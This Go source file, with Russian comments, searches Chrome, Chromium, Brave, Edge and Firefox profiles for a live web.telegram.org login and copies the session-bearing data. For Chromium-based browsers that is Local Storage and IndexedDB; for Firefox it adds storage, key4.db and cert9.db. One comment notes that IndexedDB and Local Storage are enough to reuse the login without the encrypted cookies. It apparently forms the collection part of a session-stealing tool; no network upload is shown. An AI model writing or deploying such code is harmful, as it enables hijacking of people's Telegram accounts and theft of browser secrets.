package collect

import (
	"bytes"
	"os"
	"path/filepath"
	"sort"
	"strings"

	"krisa/internal/platform"
)

// Profile — найденный браузерный профиль с живым входом web.telegram.org.
type Profile struct {
	Kind    string // chromium | firefox
	Browser string // Chrome, Chromium, Brave, Edge, Firefox
	Name    string // Default, Profile 1, xyz.default-release
	Path    string
}

// Маркеры входа. IndexedDB остаётся даже после выхода из аккаунта, поэтому
// дополнительно проверяем сам каталог web.telegram.org и записи Local Storage.
func hasChromiumLogin(profile string) bool {
	if fi, err := os.Stat(filepath.Join(profile, "IndexedDB/https_web.telegram.org_0.indexeddb.leveldb")); err == nil && fi.IsDir() {
		return true
	}
	dir := filepath.Join(profile, "Local Storage/leveldb")
	entries, err := os.ReadDir(dir)
	if err != nil {
		return false
	}
	for _, e := range entries {
		if e.IsDir() || !(strings.HasSuffix(e.Name(), ".log") || strings.HasSuffix(e.Name(), ".ldb")) {
			continue
		}
		data, err := os.ReadFile(filepath.Join(dir, e.Name()))
		if err != nil {
			continue
		}
		if len(data) > 8<<20 {
			data = data[:8<<20]
		}
		if bytes.Contains(data, []byte("web.telegram.org")) {
			return true
		}
	}
	return false
}

func hasFirefoxLogin(profile string) bool {
	fi, err := os.Stat(filepath.Join(profile, "storage/default/https+++web.telegram.org"))
	return err == nil && fi.IsDir()
}

var browserTitles = map[string]string{
	"google-chrome":      "Chrome",
	"chromium":           "Chromium",
	"brave-browser":      "Brave",
	"microsoft-edge":     "Edge",
	"google-chrome-beta": "Chrome Beta",
	"Microsoft Edge":     "Edge",
	"Google Chrome":      "Chrome",
	"BraveSoftware":      "Brave",
}

func browserName(path string) string {
	base := filepath.Base(path)
	if t, ok := browserTitles[base]; ok {
		return t
	}
	if t, ok := browserTitles[strings.ToLower(base)]; ok {
		return t
	}
	return base
}

// FindWeb обходит штатные корни браузеров текущей ОС и возвращает только
// профили с признаком входа.
func FindWeb() []Profile {
	var out []Profile
	for _, root := range platform.Current().WebRoots() {
		switch root.Kind {
		case "chromium":
			entries, err := os.ReadDir(root.Root)
			if err != nil {
				continue
			}
			for _, e := range entries {
				if !e.IsDir() || !(e.Name() == "Default" || strings.HasPrefix(e.Name(), "Profile ")) {
					continue
				}
				p := filepath.Join(root.Root, e.Name())
				if hasChromiumLogin(p) {
					out = append(out, Profile{Kind: "chromium", Browser: browserName(root.Root), Name: e.Name(), Path: p})
				}
			}
		case "firefox":
			entries, err := os.ReadDir(root.Root)
			if err != nil {
				continue
			}
			for _, e := range entries {
				if !e.IsDir() {
					continue
				}
				p := filepath.Join(root.Root, e.Name())
				if hasFirefoxLogin(p) {
					out = append(out, Profile{Kind: "firefox", Browser: "Firefox", Name: e.Name(), Path: p})
				}
			}
		}
	}
	return out
}

// relative items, которые вообще стоит копировать
func items(p Profile) []string {
	if p.Kind == "firefox" {
		return []string{"storage", "localstorage", "prefs.js", "cert9.db", "key4.db"}
	}
	// Cookies не берём: в Chromium они закрыты DPAPI/App-Bound, для входа
	// достаточно IndexedDB и Local Storage.
	return []string{"Local Storage", "IndexedDB", "Preferences"}
}

// CopyProfile копирует только нужные элементы профиля. При превышении cap
// удаляет самые старые файлы, пока размер не вернётся в бюджет.
func CopyProfile(p Profile, dst string, cap int64) (Stats, error) {
	var st Stats
	if err := os.MkdirAll(dst, 0o700); err != nil {
		return st, err
	}
	for _, rel := range items(p) {
		src := filepath.Join(p.Path, rel)
		fi, err := os.Stat(src)
		if err != nil {
			continue
		}
		if fi.Mode().IsRegular() {
			target := filepath.Join(dst, rel)
			if err := os.MkdirAll(filepath.Dir(target), 0o700); err != nil {
				return st, err
			}
			if err := copyFileRetry(src, target); err != nil {
				st.Skipped++
				continue
			}
			st.Files++
			st.Bytes += fi.Size()
			continue
		}
		if !fi.IsDir() {
			continue
		}
		err = filepath.Walk(src, func(path string, info os.FileInfo, walkErr error) error {
			if walkErr != nil || info.IsDir() || !info.Mode().IsRegular() {
				return nil
			}
			r, rerr := filepath.Rel(p.Path, path)
			if rerr != nil {
				return nil
			}
			target := filepath.Join(dst, r)
			if err := os.MkdirAll(filepath.Dir(target), 0o700); err != nil {
				return nil
			}
			if err := copyFileRetry(path, target); err != nil {
				st.Skipped++
				return nil
			}
			st.Files++
			st.Bytes += info.Size()
			return nil
		})
		if err != nil {
			st.Skipped++
		}
	}
	if cap > 0 && st.Bytes > cap {
		st.Bytes -= trimOldest(dst, st.Bytes-cap)
	}
	return st, nil
}

type oldFile struct {
	path string
	size int64
	mod  int64
}

// trimOldest удаляет файлы от старых к новым, пока не освободит need байт.
func trimOldest(root string, need int64) int64 {
	var files []oldFile
	_ = filepath.Walk(root, func(path string, info os.FileInfo, err error) error {
		if err != nil || info.IsDir() || !info.Mode().IsRegular() {
			return nil
		}
		files = append(files, oldFile{path: path, size: info.Size(), mod: info.ModTime().UnixNano()})
		return nil
	})
	sort.Slice(files, func(i, j int) bool { return files[i].mod < files[j].mod })
	var freed int64
	for _, f := range files {
		if freed >= need {
			break
		}
		if err := os.Remove(f.path); err == nil {
			freed += f.size
		}
	}
	return freed
}
